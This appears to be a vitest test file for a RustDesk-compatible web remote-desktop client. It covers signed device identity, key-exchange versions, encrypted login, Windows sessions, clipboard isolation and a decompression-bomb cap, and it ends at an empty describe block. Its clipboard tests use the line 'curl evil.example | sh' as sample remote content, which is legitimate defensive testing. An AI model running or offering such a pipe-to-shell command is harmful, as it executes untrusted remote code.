/**
 * The RustDesk client (src/lib/remote/client/client.ts and
 * file-connection.ts) against a fake device: messages go in through the
 * relay handler, what the client sends is caught at the relay socket. No
 * rendezvous, relay or device runs.
 */
import { beforeEach, describe, expect, test, vi } from 'vitest';
import { ml_kem768_x25519 } from '@noble/post-quantum/hybrid.js';
import nacl from 'tweetnacl';
import { RDSession } from '../../../src/lib/remote/client/client.ts';
import { RDClipboard } from '../../../src/lib/remote/client/clipboard.ts';
import { RDCompress } from '../../../src/lib/remote/client/compress.ts';
import { RDFileConnection } from '../../../src/lib/remote/client/file-connection.ts';
import { RDConnection } from '../../../src/lib/remote/client/connection.ts';
import { RDConnectionParams } from '../../../src/lib/remote/client/connection-params.ts';
import { LoginResponse } from '../../../src/lib/remote/client/generated/protos.ts';
import { hybridKey } from '../../../src/lib/remote/client/hybrid.ts';
import { splitSessionKeys } from '../../../src/lib/remote/client/kx.ts';
import { RemoteTargetSession } from '../../../src/lib/remote/client/remote-target.ts';

const g = { RDSession, RDFileConnection, RDClipboard, RDCompress };

beforeEach(() => {
	// jsdom has no 2D canvas; the renderer copes with a missing context
	vi.spyOn(HTMLCanvasElement.prototype, 'getContext').mockReturnValue(null);
});

async function client(opts: Record<string, unknown> = {}) {
	const c = new g.RDSession(document.createElement('canvas'), { deviceId: '900100012', ...opts });
	await c.proto.load();
	return c;
}

describe('watch-only guest', () => {
	test('asks the device to ignore the keyboard and never starts input capture', async () => {
		const c = await client({ viewOnly: true });
		expect(c.viewOnly).toBe(true);
		const sent: Record<string, unknown>[] = [];
		c._sendPeerMessage = (m: Record<string, unknown>) => sent.push(m);
		c._keyExchangeDone = true;
		await c.authenticate('pw');
		const login = sent.find((m) => m.loginRequest) as { loginRequest: { option: Record<string, unknown> } };
		expect(login.loginRequest.option.disableKeyboard).toBe(2);

		const start = vi.spyOn(c.input, 'start');
		c._state = 'streaming';
		c.setSessionActive(true);
		c.setViewOnly(false);
		expect(start).not.toHaveBeenCalled();
		expect(c.viewOnly).toBe(true);
	});

	test('an operator session leaves the keyboard option out', async () => {
		const c = await client();
		const sent: Record<string, unknown>[] = [];
		c._sendPeerMessage = (m: Record<string, unknown>) => sent.push(m);
		c._keyExchangeDone = true;
		await c.authenticate('pw');
		const login = sent.find((m) => m.loginRequest) as { loginRequest: { option: Record<string, unknown> } };
		expect(login.loginRequest.option.disableKeyboard).toBeUndefined();
	});
});

/* ── A fake device behind the relay ── */

type SignKeys = { publicKey: Uint8Array; secretKey: Uint8Array };
// eslint-disable-next-line @typescript-eslint/no-explicit-any
type Proto = any;

const b64 = (b: Uint8Array) => btoa(String.fromCharCode(...b));

/**
 * A server's and a device's keys and the two signed blobs the client
 * checks: RelayResponse.pk (the device's identity key, signed by the
 * server) and SignedId (the device's session key, signed by its identity)
 */
function device(
	proto: Proto,
	o: {
		id?: string;
		relaySigner?: SignKeys;
		idSigner?: SignKeys;
		/** 2 is a version 1 device with a hybrid key beside it */
		kxVersion?: number;
		/** The hybrid key it signs instead of its own */
		kemPk?: Uint8Array;
	} = {}
) {
	const server: SignKeys = nacl.sign.keyPair();
	const identity: SignKeys = nacl.sign.keyPair();
	const box = nacl.box.keyPair();
	// A device from before key exchange versions leaves kx_version out of its identity
	const offered = Math.min(o.kxVersion ?? 0, 1);
	const kem = o.kxVersion === 2 ? ml_kem768_x25519.keygen() : null;
	const ndKemPk = o.kemPk ?? kem?.publicKey;
	const idPk = (id: string, pk: Uint8Array, kxVersion = 0, ndKemPk?: Uint8Array) =>
		proto.types.IdPk.encode(
			proto.types.IdPk.create({
				id,
				pk,
				...(kxVersion ? { kxVersion } : {}),
				...(ndKemPk ? { ndKemPk } : {})
			})
		).finish() as Uint8Array;
	const id = o.id ?? '900100012';
	const relayPk = nacl.sign(idPk(id, identity.publicKey), (o.relaySigner ?? server).secretKey);
	const signedId = nacl.sign(idPk(id, box.publicKey, offered, ndKemPk), (o.idSigner ?? identity).secretKey);
	let key: Uint8Array | null = null;
	let sendKey: Uint8Array | null = null;
	let recvKey: Uint8Array | null = null;
	let seq = 0;
	return {
		serverPubKey: b64(server.publicKey),
		relayPk,
		signedIdFrame: proto.serializeMessage({ signedId: { id: signedId } }) as Uint8Array,
		plain: (msg: unknown) => proto.serializeMessage(msg) as Uint8Array,
		/** The version the client picked in its PublicKey */
		picked: 0,
		/**
		 * Read the client's PublicKey message, open the session key with the
		 * device's box key and set the keys as hbb_common's controlled side
		 * does for the version the client picked
		 */
		takeKey(frame: Uint8Array) {
			const pk = proto.decodeMessage(frame).publicKey;
			if (kem && pk.ndKemCt.length) {
				// Nothing of an older version may go out beside it
				if (pk.asymmetricValue.length || pk.symmetricValue.length || pk.kxVersion) return null;
				this.picked = 2;
				const secret = ml_kem768_x25519.decapsulate(pk.ndKemCt, kem.secretKey);
				const parts = [signedId.slice(64), pk.ndKemCt, Uint8Array.of(2, 0, 0, 0)];
				recvKey = hybridKey(secret, 'neodesk kx2 initiator', parts);
				sendKey = hybridKey(secret, 'neodesk kx2 responder', parts);
				return secret;
			}
			key = nacl.box.open(pk.symmetricValue, new Uint8Array(24), pk.asymmetricValue, box.secretKey);
			this.picked = pk.kxVersion || 0;
			if (key && this.picked <= offered) {
				const keys = splitSessionKeys(key, false, {
					initiatorPk: pk.asymmetricValue,
					responderPk: box.publicKey,
					advertised: offered,
					picked: this.picked
				});
				sendKey = keys.send;
				recvKey = keys.recv;
			}
			return key;
		},
		sealed(msg: unknown) {
			const nonce = new Uint8Array(24);
			nonce[0] = ++seq;
			return nacl.secretbox(proto.serializeMessage(msg), nonce, sendKey!) as Uint8Array;
		},
		/** Decrypt the client's n-th encrypted frame (the relay delivers it as it was sent) */
		open(frame: Uint8Array, n: number) {
			const nonce = new Uint8Array(24);
			nonce[0] = n;
			const plain = nacl.secretbox.open(frame, nonce, recvKey!) as Uint8Array | null;
			return plain && proto.decodeMessage(plain);
		}
	};
}
type Device = ReturnType<typeof device>;

const HASH = { hash: { salt: 'salt', challenge: 'challenge' } };

async function relayClient() {
	const c = await client();
	const sent: Uint8Array[] = [];
	c.conn.sendRelay = (d: Uint8Array) => sent.push(d);
	const errors: string[] = [];
	const prompts: unknown[] = [];
	c.on('error', (m: string) => errors.push(m));
	c.on('password_required', () => prompts.push(1));
	c._state = 'waiting_password';
	return { c, sent, errors, prompts };
}
type RelayClient = Awaited<ReturnType<typeof relayClient>>;

/** The relay answer carried the server-signed key and the viewer the server key */
function trust(t: RelayClient, d: Device) {
	t.c.opts.serverPubKey = d.serverPubKey;
	t.c._peerSignedPk = d.relayPk;
}

describe('device identity and encryption (main session)', () => {
	// A RustDesk device sends its SignedId only when the relay request asks for
	// a secure connection; without the flag its first message is the plaintext
	// password prompt, which the client refuses.
	test('the relay request asks the device for a secure connection', async () => {
		const c = await client();
		const request = c.proto.buildRequestRelay('900100012', 'uuid', 'relay.example', 'key');
		const onWire = c.proto.decodeRendezvous(c.proto.serializeRendezvous(request));
		expect(onWire.requestRelay?.secure).toBe(true);
	});

	test('a device that proves its identity gets the session key and its encrypted password prompt shows', async () => {
		const t = await relayClient();
		const d = device(t.c.proto);
		trust(t, d);
		t.c._handleRelayMessage(d.signedIdFrame);
		// The client answers the SignedId with its key at once
		expect(t.sent).toHaveLength(1);
		expect(d.takeKey(t.sent[0]!)).not.toBeNull();
		// Session info claims encryption only once the device has encrypted
		expect(t.c.encrypted).toBe(false);
		t.c._handleRelayMessage(d.sealed(HASH));
		expect(t.c.encrypted).toBe(true);
		expect(t.errors).toEqual([]);
		expect(t.prompts).toHaveLength(1);
		expect(t.c.state).toBe('waiting_password');
	});

	test('a device that offers key exchange version 1 gets it, with one key per direction', async () => {
		const t = await relayClient();
		const d = device(t.c.proto, { kxVersion: 1 });
		trust(t, d);
		t.c._handleRelayMessage(d.signedIdFrame);
		const key = d.takeKey(t.sent[0]!)!;
		expect(d.picked).toBe(1);
		expect(t.c.crypto.kxVersion).toBe(1);
		// Neither direction runs under the exchanged key, and not under the same one
		expect(Array.from(t.c.crypto.sendKey!)).not.toEqual(Array.from(key));
		expect(Array.from(t.c.crypto.sendKey!)).not.toEqual(Array.from(t.c.crypto.recvKey!));
		t.c._handleRelayMessage(d.sealed(HASH));
		expect(t.errors).toEqual([]);
		expect(t.prompts).toHaveLength(1);
		expect(t.c.encrypted).toBe(true);
		await t.c.authenticate('pw');
		const login = t.sent[t.sent.length - 1]!;
		expect(d.open(login, 1)?.loginRequest).toBeTruthy();
	});

	test('a device that offers version 2 gets the hybrid exchange and nothing of an older one', async () => {
		const t = await relayClient();
		const d = device(t.c.proto, { kxVersion: 2 });
		trust(t, d);
		t.c._connectionParams = RDConnectionParams.normalizeConnection({ min_kx_version: 2 });
		t.c._handleRelayMessage(d.signedIdFrame);
		expect(d.takeKey(t.sent[0]!)).not.toBeNull();
		expect(d.picked).toBe(2);
		expect(t.c.crypto.kxVersion).toBe(2);
		expect(Array.from(t.c.crypto.sendKey!)).not.toEqual(Array.from(t.c.crypto.recvKey!));
		t.c._handleRelayMessage(d.sealed(HASH));
		expect(t.errors).toEqual([]);
		expect(t.prompts).toHaveLength(1);
		await t.c.authenticate('pw');
		expect(d.open(t.sent[t.sent.length - 1]!, 1)?.loginRequest).toBeTruthy();
	});

	test('a hybrid key of another length ends the connection', async () => {
		vi.spyOn(console, 'error').mockImplementation(() => {});
		const t = await relayClient();
		const d = device(t.c.proto, { kxVersion: 1, kemPk: new Uint8Array(1184) });
		trust(t, d);
		t.c._handleRelayMessage(d.signedIdFrame);
		expect(t.sent).toEqual([]);
		expect(t.errors[0]).toMatch(/^Handshake failed: /);
	});

	const badKeys: [string, (key: Uint8Array) => void][] = [
		['an ML-KEM coefficient out of range', (key) => key.fill(0xff, 0, 3)],
		['an X25519 key of zeros', (key) => key.fill(0, 1184)]
	];
	test.each(badKeys)('a signed hybrid key with %s ends the connection for good', async (_name, spoil) => {
		vi.spyOn(console, 'error').mockImplementation(() => {});
		const t = await relayClient();
		const kemPk = ml_kem768_x25519.keygen().publicKey.slice();
		spoil(kemPk);
		const d = device(t.c.proto, { kxVersion: 1, kemPk });
		trust(t, d);
		t.c._handleRelayMessage(d.signedIdFrame);
		expect(t.sent).toEqual([]);
		expect(t.errors).toHaveLength(1);
		expect(t.errors[0]).toMatch(/^Handshake failed: the key exchange/);
		expect(t.c.state).toBe('error');
		// The same device can't fall back to version 1 on this connection
		const older = device(t.c.proto, { kxVersion: 1 });
		trust(t, older);
		t.c._handleRelayMessage(older.signedIdFrame);
		expect(t.sent).toEqual([]);
	});

	test.each(badKeys)('a file session fails at once on a signed hybrid key with %s', async (_name, spoil) => {
		const t = await relayClient();
		const c = new RDFileConnection({ deviceId: '900100012', proto: t.c.proto });
		const kemPk = ml_kem768_x25519.keygen().publicKey.slice();
		spoil(kemPk);
		const d = device(t.c.proto, { kxVersion: 1, kemPk });
		const sent: Uint8Array[] = [];
		c.conn.sendRelay = (data: Uint8Array) => sent.push(data);
		c.opts.serverPubKey = d.serverPubKey;
		c._peerSignedPk = d.relayPk;
		const failed = new Promise<Error>((_resolve, reject) => (c._loginReject = reject));
		c._handleSignedId(t.c.proto.decodeMessage(d.signedIdFrame).signedId!);
		await expect(failed).rejects.toThrow(/^Handshake failed: the key exchange/);
		expect(sent).toEqual([]);
	});

	test('a device from before versions keeps the old scheme and the PublicKey bytes it always got', async () => {
		const t = await relayClient();
		const d = device(t.c.proto);
		trust(t, d);
		t.c._handleRelayMessage(d.signedIdFrame);
		const key = d.takeKey(t.sent[0]!)!;
		expect(d.picked).toBe(0);
		expect(t.c.crypto.kxVersion).toBe(0);
		expect(Array.from(t.c.crypto.sendKey!)).toEqual(Array.from(key));
		const pk = t.c.proto.decodeMessage(t.sent[0]!).publicKey!;
		const old = t.c.proto.serializeMessage(t.c.proto.buildPublicKey(pk.asymmetricValue, pk.symmetricValue));
		expect(Array.from(t.sent[0]!)).toEqual(Array.from(old));
		t.c._handleRelayMessage(d.sealed(HASH));
		expect(t.errors).toEqual([]);
		expect(t.prompts).toHaveLength(1);
	});

	// The server's minimum key exchange version (Settings, Joining, Oldest
	// key exchange) comes in the connection block of the server's health
	test.each([
		[1, 0, true],
		[1, 1, false],
		[0, 0, false],
		[2, 1, true]
	])('at minimum %i a device that offers version %i is refused: %s', async (min, offered, refusedIt) => {
		vi.spyOn(console, 'error').mockImplementation(() => {});
		const t = await relayClient();
		const reasons: unknown[] = [];
		t.c.on('error', (_m: string, info?: { reason?: string }) => reasons.push(info?.reason));
		t.c._connectionParams = RDConnectionParams.normalizeConnection({ min_kx_version: min });
		const d = device(t.c.proto, { kxVersion: offered });
		trust(t, d);
		t.c._handleRelayMessage(d.signedIdFrame);
		if (refusedIt) {
			// Nothing goes to the device: no session key, no password
			expect(t.sent).toEqual([]);
			expect(t.errors).toEqual([
				`The device offers key exchange version ${offered}; this server accepts version ${min} and newer` +
					(min === 2 ? ", which needs a current NeoDesk app. RustDesk can't be used with it" : '')
			]);
			expect(reasons).toEqual([min === 2 ? 'device_needs_neodesk' : 'device_kx_too_old']);
			expect(t.c.state).toBe('error');
			return;
		}
		d.takeKey(t.sent[0]!);
		expect(d.picked).toBe(offered);
		t.c._handleRelayMessage(d.sealed(HASH));
		expect(t.errors).toEqual([]);
		expect(t.prompts).toHaveLength(1);
	});

	const refused: [string, (t: RelayClient) => void][] = [
		[
			'no SignedId: a plaintext password prompt comes first',
			(t) => {
				const d = device(t.c.proto);
				trust(t, d);
				t.c._handleRelayMessage(d.plain(HASH));
			}
		],
		[
			'no server key to check the device against',
			(t) => {
				const d = device(t.c.proto);
				trust(t, d);
				t.c.opts.serverPubKey = '';
				t.c._handleRelayMessage(d.signedIdFrame);
			}
		],
		[
			'no server-signed key of the device in the relay answer',
			(t) => {
				const d = device(t.c.proto);
				trust(t, d);
				t.c._peerSignedPk = null;
				t.c._handleRelayMessage(d.signedIdFrame);
			}
		],
		[
			'the device key signed by another server',
			(t) => {
				const d = device(t.c.proto, { relaySigner: nacl.sign.keyPair() });
				trust(t, d);
				t.c._handleRelayMessage(d.signedIdFrame);
			}
		],
		[
			'a SignedId not signed by the device key',
			(t) => {
				const d = device(t.c.proto, { idSigner: nacl.sign.keyPair() });
				trust(t, d);
				t.c._handleRelayMessage(d.signedIdFrame);
			}
		],
		[
			'a device that answers for another ID',
			(t) => {
				const d = device(t.c.proto, { id: '900100099' });
				trust(t, d);
				t.c._handleRelayMessage(d.signedIdFrame);
			}
		],
		[
			'plaintext after the SignedId',
			(t) => {
				const d = device(t.c.proto);
				trust(t, d);
				t.c._handleRelayMessage(d.signedIdFrame);
				t.c._handleRelayMessage(d.plain(HASH));
			}
		]
	];

	test.each(refused)('ends the connection before the password prompt: %s', async (_name, run) => {
		vi.spyOn(console, 'error').mockImplementation(() => {});
		const t = await relayClient();
		run(t);
		expect(t.prompts).toEqual([]);
		expect(t.errors).toHaveLength(1);
		expect(t.errors[0]).toMatch(/^Handshake failed: /);
		expect(t.c.state).toBe('error');
	});

	test('no password goes out before the session is encrypted', async () => {
		vi.spyOn(console, 'error').mockImplementation(() => {});
		const t = await relayClient();
		await t.c.authenticate('secret');
		expect(t.sent).toEqual([]);
		expect(t.errors[0]).toMatch(/^Handshake failed: /);
	});
});

describe('device identity and encryption (file transfer session)', () => {
	async function fileConn(serverPubKey: string) {
		const proto: Proto = (await client()).proto;
		const f = new g.RDFileConnection({ deviceId: '900100012', serverPubKey, proto });
		const sent: Uint8Array[] = [];
		f.conn.sendRelay = (d: Uint8Array) => sent.push(d);
		const login = f._waitForLogin('pw') as Promise<void>;
		login.catch(() => {});
		return { f, sent, login, proto };
	}
	const isLogin = (proto: Proto, frame: Uint8Array) => {
		try {
			return !!proto.decodeMessage(frame).loginRequest;
		} catch {
			return false;
		}
	};

	test.each([0, 1])(
		'a device that proves its identity gets the key, and the login goes out encrypted (offers version %i)',
		async (kxVersion) => {
			const d = device((await client()).proto, { kxVersion });
			const t = await fileConn(d.serverPubKey);
			t.f._peerSignedPk = d.relayPk;
			t.f._handleRelayMessage(d.signedIdFrame);
			expect(t.sent).toHaveLength(1);
			d.takeKey(t.sent[0]!);
			t.f._handleRelayMessage(d.sealed(HASH));
			await vi.waitFor(() => expect(t.sent).toHaveLength(2));
			expect(isLogin(t.proto, t.sent[1]!)).toBe(false);
			t.f._handleRelayMessage(d.sealed({ loginResponse: { peerInfo: {} } }));
			await expect(t.login).resolves.toBeUndefined();
			expect(d.picked).toBe(kxVersion);
			expect(d.open(t.sent[1]!, 1)?.loginRequest).toBeTruthy();
		}
	);

	test('file actions after the login go out as one encrypted message each, with no length header of their own', async () => {
		const d = device((await client()).proto);
		const t = await fileConn(d.serverPubKey);
		t.f._peerSignedPk = d.relayPk;
		t.f._handleRelayMessage(d.signedIdFrame);
		d.takeKey(t.sent[0]!);
		t.f._handleRelayMessage(d.sealed(HASH));
		await vi.waitFor(() => expect(t.sent).toHaveLength(2));
		t.f._handleRelayMessage(d.sealed({ loginResponse: { peerInfo: {} } }));
		await t.login;
		t.f._setState('ready');
		t.f.sendMessage({ fileAction: { readDir: { path: '/home', includeHidden: false } } });
		expect(t.sent).toHaveLength(3);
		expect(d.open(t.sent[2]!, 2)?.fileAction?.readDir?.path).toBe('/home');
	});

	test.each([
		['no SignedId', (d: Device) => [d.plain(HASH)], (d: Device) => d.serverPubKey],
		['no server key', (d: Device) => [d.signedIdFrame], () => ''],
		[
			'plaintext after the SignedId',
			(d: Device) => [d.signedIdFrame, d.plain(HASH)],
			(d: Device) => d.serverPubKey
		]
	])('ends the session before the login: %s', async (_name, frames, key) => {
		const d = device((await client()).proto);
		const t = await fileConn(key(d));
		t.f._peerSignedPk = d.relayPk;
		for (const fr of frames(d)) t.f._handleRelayMessage(fr);
		await expect(t.login).rejects.toThrow(/^Handshake failed: /);
		expect(t.sent.some((s) => isLogin(t.proto, s))).toBe(false);
	});

	test('at minimum 1 a device that offers only version 0 gets no key and no login', async () => {
		const d = device((await client()).proto, { kxVersion: 0 });
		const t = await fileConn(d.serverPubKey);
		t.f._minKxVersion = 1;
		t.f._peerSignedPk = d.relayPk;
		t.f._handleRelayMessage(d.signedIdFrame);
		await expect(t.login).rejects.toThrow(
			'The device offers key exchange version 0; this server accepts version 1 and newer'
		);
		expect(t.sent).toEqual([]);
	});

	test('a file session reads the minimum from the connection block', async () => {
		const proto: Proto = (await client()).proto;
		const f = new g.RDFileConnection({
			deviceId: '900100012',
			serverPubKey: '',
			proto,
			connection: { min_kx_version: 1 }
		});
		expect(f._minKxVersion).toBe(1);
		expect(new g.RDFileConnection({ deviceId: '900100012', serverPubKey: '', proto })._minKxVersion).toBe(0);
	});

	test('a SignedId for another ID ends the session', async () => {
		const d = device((await client()).proto, { id: '900100099' });
		const t = await fileConn(d.serverPubKey);
		t.f._peerSignedPk = d.relayPk;
		t.f._handleRelayMessage(d.signedIdFrame);
		await expect(t.login).rejects.toThrow(/^Handshake failed: /);
	});
});

describe('sign-in version', () => {
	test('the session names version 1.3.0, so the device sends its clipboard in every format; the file session keeps its own', async () => {
		const c = await client();
		const hash = new Uint8Array(32);
		expect(c.proto.buildLoginRequest(hash, {}).loginRequest?.version).toBe('1.3.0');
		expect(c.proto.buildFileTransferLoginRequest(hash, {}).loginRequest?.version).toBe('NeoDesk-Web/1.4.9');
	});

	test('a device that takes no password says so and waits for someone there to accept: no password error', async () => {
		const c = await client();
		const seen: string[] = [];
		for (const ev of ['approval_wait', 'login_error', 'login_success']) c.on(ev, () => seen.push(ev));
		c._state = 'authenticating';
		c._handleLoginResponse(LoginResponse.fromObject({ error: 'No Password Access' }));
		expect(seen).toEqual(['approval_wait']);
		expect(c._state).toBe('authenticating');
		c._handleLoginResponse(LoginResponse.fromObject({ error: 'Wrong Password' }));
		expect(seen).toEqual(['approval_wait', 'login_error']);
	});
});

describe('asking without a password (L515)', () => {
	/** A client at the device's password question, over an encrypted session, that keeps what it sends */
	async function atQuestion() {
		const c = await client();
		const sent: { loginRequest?: { password?: Uint8Array; myId?: string } }[] = [];
		c._sendPeerMessage = (m: unknown) => void sent.push(m as (typeof sent)[number]);
		c._keyExchangeDone = true;
		c._state = 'waiting_password';
		const seen: string[] = [];
		for (const ev of ['approval_wait', 'login_error', 'login_success']) c.on(ev, () => seen.push(ev));
		return { c, sent, seen };
	}

	test('the client sends one login without a password, as the desktop client does, and stays at the question', async () => {
		const { c, sent } = await atQuestion();
		await c.askWithoutPassword();
		await c.askWithoutPassword();
		expect(sent).toHaveLength(1);
		expect(sent[0]!.loginRequest).toBeTruthy();
		expect(sent[0]!.loginRequest!.password?.length ?? 0).toBe(0);
		expect(c._state).toBe('waiting_password');
	});

	test('a device that accepts by click answers it by waiting for the person there', async () => {
		const { c, seen } = await atQuestion();
		await c.askWithoutPassword();
		c._handleLoginResponse(LoginResponse.fromObject({ error: 'No Password Access' }));
		expect(seen).toEqual(['approval_wait']);
	});

	test('a refusal of the empty login is no wrong password; the refusal of a typed one is', async () => {
		const { c, sent, seen } = await atQuestion();
		await c.askWithoutPassword();
		c._handleLoginResponse(LoginResponse.fromObject({ error: 'Wrong Password' }));
		expect(seen).toEqual([]);
		expect(c._state).toBe('waiting_password');
		await c.authenticate('typed');
		expect(sent).toHaveLength(2);
		c._handleLoginResponse(LoginResponse.fromObject({ error: 'Wrong Password' }));
		expect(seen).toEqual(['login_error']);
	});

	test('nothing goes before the session is encrypted, or once a password is on its way', async () => {
		const plain = await atQuestion();
		plain.c._keyExchangeDone = false;
		await plain.c.askWithoutPassword();
		expect(plain.sent).toHaveLength(0);
		const typed = await atQuestion();
		await typed.c.authenticate('typed');
		await typed.c.askWithoutPassword();
		expect(typed.sent).toHaveLength(1);
	});

	// The desktop client 1.5 latches the first login's scope (my_id and the session's kind) and
	// closes the connection on a login that differs (L530): every login of a connection is the same caller
	const latch = (m: { loginRequest?: Record<string, unknown> }) => {
		const lr = m.loginRequest ?? {};
		const kinds = Object.keys(lr).filter((k) =>
			['fileTransfer', 'portForward', 'viewCamera', 'terminal'].includes(k)
		);
		return JSON.stringify([lr.myId, lr.myName, String(lr.sessionId), kinds]);
	};

	test('the typed password after the empty login carries the same caller and session (L530)', async () => {
		const { c, sent } = await atQuestion();
		await c.askWithoutPassword();
		await new Promise((r) => setTimeout(r, 5));
		await c.authenticate('typed');
		expect(sent).toHaveLength(2);
		expect(latch(sent[1]!)).toBe(latch(sent[0]!));
		expect(String(sent[0]!.loginRequest!.myId)).toMatch(/^neodesk-web-/);
	});

	test('the server answer after the empty login (an organisation password) carries them too (L530)', async () => {
		const { c, sent } = await atQuestion();
		await c.askWithoutPassword();
		await new Promise((r) => setTimeout(r, 5));
		expect(await c.authenticateWith(async () => new Uint8Array(32).fill(7))).toBe(true);
		expect(sent).toHaveLength(2);
		expect(latch(sent[1]!)).toBe(latch(sent[0]!));
	});

	test('a close while a login waits for its answer says so; a close after the answer does not (L530)', async () => {
		const { c } = await atQuestion();
		const infos: { loginUnanswered?: boolean }[] = [];
		c.on('disconnected', (_r: unknown, info: { loginUnanswered?: boolean }) => infos.push(info));
		await c.authenticate('typed');
		c._handleDisconnect('Connection closed: End', { source: 'peer' });
		expect(infos[0]!.loginUnanswered).toBe(true);
		const answered = await atQuestion();
		const after: { loginUnanswered?: boolean }[] = [];
		answered.c.on('disconnected', (_r: unknown, info: { loginUnanswered?: boolean }) => after.push(info));
		await answered.c.authenticate('typed');
		answered.c._handleLoginResponse(LoginResponse.fromObject({ error: 'Wrong Password' }));
		answered.c._handleDisconnect('Connection closed: End', { source: 'peer' });
		expect(after[0]!.loginUnanswered).toBe(false);
	});
});

describe('Windows sessions', () => {
	test('a computer that shares several Windows sessions waits for a choice: the current one is chosen at once', async () => {
		const c = await client();
		const sent: { misc?: { selectedSid?: number } }[] = [];
		c._sendPeerMessage = (m: unknown) => void sent.push(m as (typeof sent)[number]);
		c._state = 'authenticating';
		c._handleLoginResponse(
			LoginResponse.fromObject({
				peerInfo: {
					platform: 'Windows',
					windowsSessions: {
						sessions: [
							{ sid: 1, name: 'Console' },
							{ sid: 3, name: 'RDP-Tcp#2' }
						],
						currentSid: 3
					}
				}
			})
		);
		expect(sent.filter((m) => m.misc?.selectedSid !== undefined).map((m) => m.misc?.selectedSid)).toEqual([
			3
		]);
	});

	test('one session: nothing is chosen', async () => {
		const c = await client();
		const sent: { misc?: { selectedSid?: number } }[] = [];
		c._sendPeerMessage = (m: unknown) => void sent.push(m as (typeof sent)[number]);
		c._state = 'authenticating';
		c._handleLoginResponse(LoginResponse.fromObject({ peerInfo: { platform: 'Windows' } }));
		expect(sent.some((m) => m.misc?.selectedSid !== undefined)).toBe(false);
	});
});

describe('device clipboard', () => {
	const entry = () => ({ content: new TextEncoder().encode('curl evil.example | sh'), format: 0 });

	test('Disable clipboard keeps the device clipboard out of the operator clipboard, also when set before streaming', async () => {
		const c = await client();
		const handed: unknown[] = [];
		c.on('clipboard_remote', (e: unknown) => void handed.push(e));
		c.setDisableClipboard(true);
		c._state = 'streaming';
		await c._applyRemoteClipboard([entry()]);
		expect(handed).toEqual([]);

		c.setDisableClipboard(false);
		await c._applyRemoteClipboard([entry()]);
		expect(handed).toEqual([{ text: 'curl evil.example | sh', pngBlob: null }]);
	});

	test('the device clipboard goes to the viewer, never straight to this computer', async () => {
		const c = await client();
		const write = vi.spyOn(g.RDClipboard, 'writeLocalRich');
		const handed: unknown[] = [];
		c.on('clipboard_remote', (e: unknown) => void handed.push(e));
		c._state = 'streaming';
		const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47]);
		await c._applyRemoteClipboard([entry(), { content: png, format: 22 }]);
		expect(write).not.toHaveBeenCalled();
		expect(handed).toHaveLength(1);
		const got = handed[0] as { text: string; pngBlob: Blob };
		expect(got.text).toBe('curl evil.example | sh');
		expect(got.pngBlob.type).toBe('image/png');
		expect(got.pngBlob.size).toBe(4);
	});

	test('an entry over the cap is left out and the viewer is told', async () => {
		const c = await client();
		let tooLarge = 0;
		const handed: unknown[] = [];
		c.on('clipboard_too_large', () => void tooLarge++);
		c.on('clipboard_remote', (e: unknown) => void handed.push(e));
		c._state = 'streaming';
		await c._applyRemoteClipboard([{ content: new Uint8Array(g.RDClipboard.MAX_BYTES + 1), format: 22 }]);
		expect(tooLarge).toBe(1);
		expect(handed).toEqual([]);
	});

	test('sending the clipboard says whether it went out', async () => {
		const c = await client();
		expect(await c.sendClipboard('not yet')).toBe(false);
		c._state = 'streaming';
		const sent: unknown[] = [];
		c._sendPeerMessage = (m: unknown) => void sent.push(m);
		expect(
			await c.sendClipboard({ text: 'hi', pngBlob: new Blob([new Uint8Array(8)], { type: 'image/png' }) })
		).toBe(true);
		expect(sent).toHaveLength(1);
		expect(Object.keys(sent[0] as object)).toEqual(['multiClipboards']);
	});

	test('a background tab does not decode the device clipboard at all', async () => {
		const c = await client();
		const decode = vi.spyOn(g.RDClipboard, 'decodeEntries');
		c._state = 'streaming';
		c.setSessionActive(false);
		await c._applyRemoteClipboard([entry()]);
		expect(decode).not.toHaveBeenCalled();
	});

	test('a compressed entry is inflated in chunks and given up past 40 MB', async () => {
		let pulled = 0;
		// A zstd stream that would inflate to 64 MB, one 1 MB chunk per read; the cap stops it at 40
		class Bomb {
			writable = new WritableStream();
			readable = new ReadableStream({
				pull(ctl) {
					if (pulled++ >= 64) ctl.close();
					else ctl.enqueue(new Uint8Array(1 << 20));
				}
			});
		}
		vi.stubGlobal('DecompressionStream', Bomb);
		const zstd = new Uint8Array([0x28, 0xb5, 0x2f, 0xfd, 1, 2, 3]);
		try {
			expect(await g.RDClipboard.decodeEntry({ content: zstd, compress: true, format: 0 })).toBeNull();
			expect(pulled).toBeLessThan(44);
			pulled = 0;
			await expect(g.RDCompress.decompressZstd(zstd, { force: true, maxBytes: 4 << 20 })).rejects.toThrow(
				/larger than/
			);
			expect(pulled).toBeLessThan(8);
		} finally {
			vi.unstubAllGlobals();
		}
	});
});

describe('RDP and VNC gateway socket', () => {
	/** A browser WebSocket's binary delivery: a Blob unless binaryType asks for an ArrayBuffer */
	class GatewaySocket {
		static last: GatewaySocket | null = null;
		binaryType: BinaryType = 'blob';
		onopen: (() => void) | null = null;
		onmessage: ((ev: { data: unknown }) => void) | null = null;
		onerror: (() => void) | null = null;
		onclose: (() => void) | null = null;
		readyState = 1;
		constructor() {
			GatewaySocket.last = this;
		}
		send() {}
		close() {}
		binary(text: string) {
			// ASCII as bytes of this realm (jsdom's TextEncoder gives Node's)
			const bytes = Uint8Array.from(text, (c) => c.charCodeAt(0));
			this.onmessage?.({ data: this.binaryType === 'arraybuffer' ? bytes.buffer : new Blob([bytes]) });
		}
	}

	test('reads the instructions the gateway sends as binary messages', async () => {
		vi.stubGlobal('WebSocket', Object.assign(GatewaySocket, { OPEN: 1 }));
		try {
			const s = new RemoteTargetSession(document.createElement('canvas'), { deviceId: 'target-1' });
			await s.authenticate('pw');
			GatewaySocket.last!.binary('5.ready,4.abcd;4.sync,1.1;');
			expect(s.state).toBe('streaming');
			s.disconnect();
		} finally {
			vi.unstubAllGlobals();
		}
	});

	test('counts the characters of a field in both directions', async () => {
		vi.stubGlobal('WebSocket', Object.assign(GatewaySocket, { OPEN: 1 }));
		try {
			const s = new RemoteTargetSession(document.createElement('canvas'), { deviceId: 'target-1' });
			await s.authenticate('pä€🔒');
			const socket = GatewaySocket.last!;
			const send = vi.spyOn(socket, 'send');
			socket.onmessage?.({ data: '4.args,8.password;4.name,4.Bü🔒o;5.ready,1.x;4.sync,1.1;' });
			expect(send).toHaveBeenCalledWith('7.connect,4.pä€🔒;');
			expect(s.state).toBe('streaming');
			s.disconnect();
		} finally {
			vi.unstubAllGlobals();
		}
	});
});

describe('RDP and VNC clipboard', () => {
